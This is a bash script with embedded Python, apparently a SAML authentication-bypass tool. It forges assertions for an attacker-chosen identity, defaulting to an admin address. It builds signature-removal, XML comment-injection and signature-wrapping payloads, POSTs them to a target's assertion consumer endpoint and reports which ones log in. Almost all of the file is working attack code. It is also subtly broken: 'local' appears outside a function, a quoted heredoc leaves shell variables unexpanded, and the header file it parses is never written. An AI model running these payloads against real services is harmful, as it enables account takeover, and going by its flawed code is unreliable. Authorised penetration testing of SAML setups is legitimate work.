#!/usr/bin/env bash
set -euo pipefail

usage() {
    cat <<EOF
Usage: $(basename "$0") [OPTIONS] <target> <output_dir>

Test SAML authentication for bypass vulnerabilities.

Arguments:
  target       SAML ACS (Assertion Consumer Service) URL
  output_dir   Directory to store results

Options:
  -r <resp>    Base64-encoded SAML response to analyze and attack
  -f <file>    File containing SAML response (raw XML or base64)
  -e <email>   Email/NameID to use in forged assertions [default: admin@example.com]
  -H <header>  Extra header (can be specified multiple times)
  -h           Show this help message

Exit codes:
  0  Success
  1  General error
  3  Rate limit detected
  4  Tool crash
  5  Fatal error
EOF
    exit 1
}

SAML_RESPONSE_B64=""
SAML_FILE=""
TARGET_EMAIL="admin@example.com"
EXTRA_HEADERS=()
TARGET=""
OUTPUT_DIR=""

while getopts ":r:f:e:H:h" opt; do
    case $opt in
        r) SAML_RESPONSE_B64="$OPTARG" ;;
        f) SAML_FILE="$OPTARG" ;;
        e) TARGET_EMAIL="$OPTARG" ;;
        H) EXTRA_HEADERS+=("-H" "$OPTARG") ;;
        h) usage ;;
        :) echo "[ERROR] Option -$OPTARG requires an argument." >&2; exit 1 ;;
        \?) echo "[ERROR] Unknown option: -$OPTARG" >&2; exit 1 ;;
    esac
done
shift $((OPTIND - 1))

TARGET="${1:-}"
OUTPUT_DIR="${2:-}"

if [[ -z "$TARGET" || -z "$OUTPUT_DIR" ]]; then
    echo "[ERROR] target and output_dir are required." >&2
    usage
fi

# --- Tool check ---
if ! command -v python3 &>/dev/null; then
    echo "[ERROR] python3 is not installed or not in PATH." >&2
    exit 5
fi

if ! command -v curl &>/dev/null; then
    echo "[ERROR] curl is not installed or not in PATH." >&2
    exit 5
fi

mkdir -p "$OUTPUT_DIR"
RESULT_FILE="$OUTPUT_DIR/saml_results.json"
ATTACKS_DIR="$OUTPUT_DIR/saml_attacks"
mkdir -p "$ATTACKS_DIR"

CURL_ARGS=(-s -m 30 -D - "${EXTRA_HEADERS[@]}")

# --- Step 1: Decode SAML Response ---
SAML_XML=""

if [[ -n "$SAML_FILE" && -f "$SAML_FILE" ]]; then
    # Try to inflate if it looks base64
    SAML_XML=$(python3 -c "
import base64, zlib, sys
content = open('$SAML_FILE', 'rb').read()
# Try base64 decode
try:
    decoded = base64.b64decode(content)
    # Try inflate
    try:
        print(zlib.decompress(decoded, -15).decode('utf-8'))
    except:
        print(decoded.decode('utf-8'))
except:
    print(content.decode('utf-8'))
" 2>/dev/null || cat "$SAML_FILE")
elif [[ -n "$SAML_RESPONSE_B64" ]]; then
    SAML_XML=$(python3 -c "
import base64, zlib
data = '$SAML_RESPONSE_B64'
decoded = base64.b64decode(data)
try:
    print(zlib.decompress(decoded, -15).decode('utf-8'))
except:
    print(decoded.decode('utf-8'))
" 2>/dev/null || true)
fi

if [[ -z "$SAML_XML" ]]; then
    echo "[WARN] No valid SAML response provided. Generating minimal test assertion." >&2
    SAML_XML='<?xml version="1.0" encoding="UTF-8"?>
<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol"
    xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion"
    ID="_placeholder" Version="2.0">
  <saml:Assertion ID="_assertion_placeholder" Version="2.0">
    <saml:Subject>
      <saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress">placeholder@example.com</saml:NameID>
    </saml:Subject>
    <saml:AuthnStatement AuthnInstant="2024-01-01T00:00:00Z"/>
    <saml:AttributeStatement>
      <saml:Attribute Name="email">
        <saml:AttributeValue>placeholder@example.com</saml:AttributeValue>
      </saml:Attribute>
    </saml:AttributeStatement>
  </saml:Assertion>
</samlp:Response>'
fi

echo "$SAML_XML" > "$ATTACKS_DIR/original.xml"
echo "[INFO] SAML XML saved to $ATTACKS_DIR/original.xml" >&2

# --- Generate attack payloads ---
echo "[INFO] Generating XSW and other SAML attack payloads..." >&2

python3 - <<'PYEOF' > "$ATTACKS_DIR/attacks.json"
import json, base64, re, sys, os

xml = open(os.path.join("$ATTACKS_DIR", "original.xml")).read()
email = "$TARGET_EMAIL"

attacks = {}

def b64_encode(s):
    if isinstance(s, str):
        s = s.encode()
    return base64.b64encode(s).decode()

# Extract nameid for modification
nameid_match = re.search(r'<saml:NameID[^>]*>([^<]+)</saml:NameID>', xml)
original_email = nameid_match.group(1) if nameid_match else "user@example.com"

# Replace email in XML
def replace_email(x, new_email):
    x = re.sub(r'<saml:NameID[^>]*>[^<]+</saml:NameID>',
                f'<saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress">{new_email}</saml:NameID>',
                x)
    x = re.sub(r'(<saml:AttributeValue[^>]*>)[^<]+(</saml:AttributeValue>)',
                f'\\g<1>{new_email}\\g<2>', x)
    return x

# --- Attack 1: Simple email substitution (no sig validation check) ---
simple_modified = replace_email(xml, email)
attacks["simple_email_sub"] = {
    "description": "Simple email/NameID substitution",
    "xml": simple_modified,
    "b64": b64_encode(simple_modified)
}

# --- Attack 2: Signature removal ---
sig_removed = re.sub(r'<(?:ds:)?Signature[^>]*>.*?</(?:ds:)?Signature>', '', simple_modified, flags=re.DOTALL)
attacks["signature_removed"] = {
    "description": "SAML response with Signature element removed",
    "xml": sig_removed,
    "b64": b64_encode(sig_removed)
}

# --- Attack 3: XML Comment Injection ---
# Inject comment to confuse NameID parser
comment_xml = replace_email(xml, f"admin<!---->{original_email.split('@')[0]}@{original_email.split('@')[1] if '@' in original_email else 'example.com'}")
comment_xml2 = xml.replace(original_email, f"{email.split('@')[0]}<!--\n-->{email.split('@')[1] if '@' in email else 'example.com'}")
attacks["xml_comment_injection"] = {
    "description": "XML comment injection to split NameID",
    "xml": comment_xml2,
    "b64": b64_encode(comment_xml2)
}

# --- XSW Patterns (XML Signature Wrapping) ---
# XSW requires knowledge of the structure; we generate variants

# XSW1: Response ID changed, move original assertion to extensions
xsw1 = re.sub(r'<samlp:Response([^>]*)ID="([^"]*)"',
               f'<samlp:Response\\1ID="_xsw1_response"', simple_modified)
attacks["xsw1_response_id_change"] = {
    "description": "XSW1: Change Response ID",
    "xml": xsw1,
    "b64": b64_encode(xsw1)
}

# XSW2: Assertion ID changed
xsw2 = re.sub(r'<saml:Assertion([^>]*)ID="([^"]*)"',
               f'<saml:Assertion\\1ID="_xsw2_assertion"', simple_modified)
attacks["xsw2_assertion_id_change"] = {
    "description": "XSW2: Change Assertion ID",
    "xml": xsw2,
    "b64": b64_encode(xsw2)
}

# XSW3: Wrap with outer assertion
# Insert a malicious unsigned assertion before the signed one
outer_assertion = f'''<saml:Assertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" ID="_outer_evil" Version="2.0">
  <saml:Subject>
    <saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress">{email}</saml:NameID>
  </saml:Subject>
  <saml:AuthnStatement AuthnInstant="2024-01-01T00:00:00Z"/>
</saml:Assertion>'''

xsw3 = xml.replace('<saml:Assertion', outer_assertion + '\n<saml:Assertion', 1)
attacks["xsw3_outer_assertion"] = {
    "description": "XSW3: Inject outer unsigned assertion before signed one",
    "xml": xsw3,
    "b64": b64_encode(xsw3)
}

# XSW4: Duplicate assertion with different NameID
duplicate = xml + '\n' + replace_email(xml, email)
attacks["xsw4_duplicate_assertion"] = {
    "description": "XSW4: Duplicate assertion with attacker email",
    "xml": duplicate,
    "b64": b64_encode(duplicate)
}

# XSW5-8 patterns
for xsw_num, desc, modifier in [
    (5, "XSW5: Response wrapping with extensions", lambda x: x.replace('</samlp:Response>', f'<samlp:Extensions>{outer_assertion}</samlp:Extensions></samlp:Response>')),
    (6, "XSW6: EncryptedAssertion wrapping", lambda x: x.replace('</samlp:Response>', f'<saml:EncryptedAssertion>{replace_email(xml, email)}</saml:EncryptedAssertion></samlp:Response>')),
    (7, "XSW7: Nested conditions bypass", lambda x: re.sub(r'<saml:Conditions[^>]*/>', f'<saml:Conditions NotOnOrAfter="2099-12-31T23:59:59Z"/>', x)),
    (8, "XSW8: Multiple NameID values", lambda x: x.replace(f'>{original_email}<', f'>{email} {original_email}<')),
]:
    try:
        modified = modifier(simple_modified)
        attacks[f"xsw{xsw_num}"] = {
            "description": desc,
            "xml": modified,
            "b64": b64_encode(modified)
        }
    except Exception as e:
        attacks[f"xsw{xsw_num}"] = {"description": desc, "error": str(e)}

print(json.dumps(attacks, indent=2, ensure_ascii=False))
PYEOF

# --- Test each attack against ACS endpoint ---
echo "[INFO] Testing SAML attacks against $TARGET..." >&2
FINDINGS=()

while IFS='|' read -r ATTACK_NAME ATTACK_B64 ATTACK_DESC; do
    [[ -z "$ATTACK_NAME" ]] && continue

    local RESP_FILE="$ATTACKS_DIR/${ATTACK_NAME}_resp.txt"
    local HDR_FILE="$ATTACKS_DIR/${ATTACK_NAME}_headers.txt"

    local HTTP_CODE
    HTTP_CODE=$(curl "${CURL_ARGS[@]}" \
        -X POST \
        -H "Content-Type: application/x-www-form-urlencoded" \
        --data-urlencode "SAMLResponse=${ATTACK_B64}" \
        -o "$RESP_FILE" \
        -w "%{http_code}" \
        "$TARGET" 2>/dev/null || echo "000")

    local RESP_CONTENT
    RESP_CONTENT=$(cat "$RESP_FILE" 2>/dev/null || true)
    local LOCATION
    LOCATION=$(grep -i "^location:" "$HDR_FILE" 2>/dev/null | head -1 | cut -d: -f2- | tr -d '\r ' || true)

    local BYPASS=false
    # Check for successful authentication indicators
    if [[ "$HTTP_CODE" == "302" ]] && echo "$LOCATION" | grep -qvE "error|login|failed|invalid" 2>/dev/null; then
        BYPASS=true
        echo "[CRITICAL] SAML bypass success: $ATTACK_NAME -> Location: $LOCATION" >&2
    elif [[ "$HTTP_CODE" == "200" ]] && echo "$RESP_CONTENT" | grep -qiE "dashboard|welcome|logout|signed.in" 2>/dev/null; then
        BYPASS=true
        echo "[CRITICAL] SAML bypass success: $ATTACK_NAME (HTTP 200 with auth content)" >&2
    fi

    FINDINGS+=("{\"attack\": $(python3 -c "import json; print(json.dumps('$ATTACK_NAME'))"), \"description\": $(python3 -c "import json; print(json.dumps('$ATTACK_DESC'))"), \"http_code\": \"$HTTP_CODE\", \"bypass_detected\": $BYPASS, \"location\": $(python3 -c "import json; print(json.dumps('$LOCATION'))")}")

done < <(python3 -c "
import json
with open('$ATTACKS_DIR/attacks.json') as f:
    attacks = json.load(f)
for name, data in attacks.items():
    if isinstance(data, dict) and 'b64' in data:
        desc = data.get('description', '')
        b64 = data.get('b64', '')
        print(f'{name}|{b64}|{desc}')
" 2>/dev/null || true)

# --- Build final JSON ---
python3 - <<PYEOF > "$RESULT_FILE"
import json
import os

findings_raw = r"""$(printf '%s\n' "${FINDINGS[@]:-}")"""
findings = []
for line in findings_raw.splitlines():
    line = line.strip()
    if line.startswith("{"):
        try:
            findings.append(json.loads(line))
        except:
            pass

bypasses = [f for f in findings if f.get("bypass_detected")]

# Load attack details
attacks = {}
attacks_file = "$ATTACKS_DIR/attacks.json"
if os.path.exists(attacks_file):
    with open(attacks_file) as f:
        try:
            attacks = json.load(f)
        except:
            pass

output = {
    "scan_type": "saml_attack",
    "target": "$TARGET",
    "email_used": "$TARGET_EMAIL",
    "attacks_tested": len(findings),
    "bypasses_detected": len(bypasses),
    "vulnerable": len(bypasses) > 0,
    "bypass_findings": bypasses,
    "all_findings": findings,
    "attack_types": list(attacks.keys()),
    "meta": {
        "attacks_dir": "$ATTACKS_DIR",
        "xsw_patterns_tested": 8
    }
}
print(json.dumps(output, indent=2, ensure_ascii=False))
PYEOF

echo "[INFO] Results written to $RESULT_FILE" >&2
exit 0
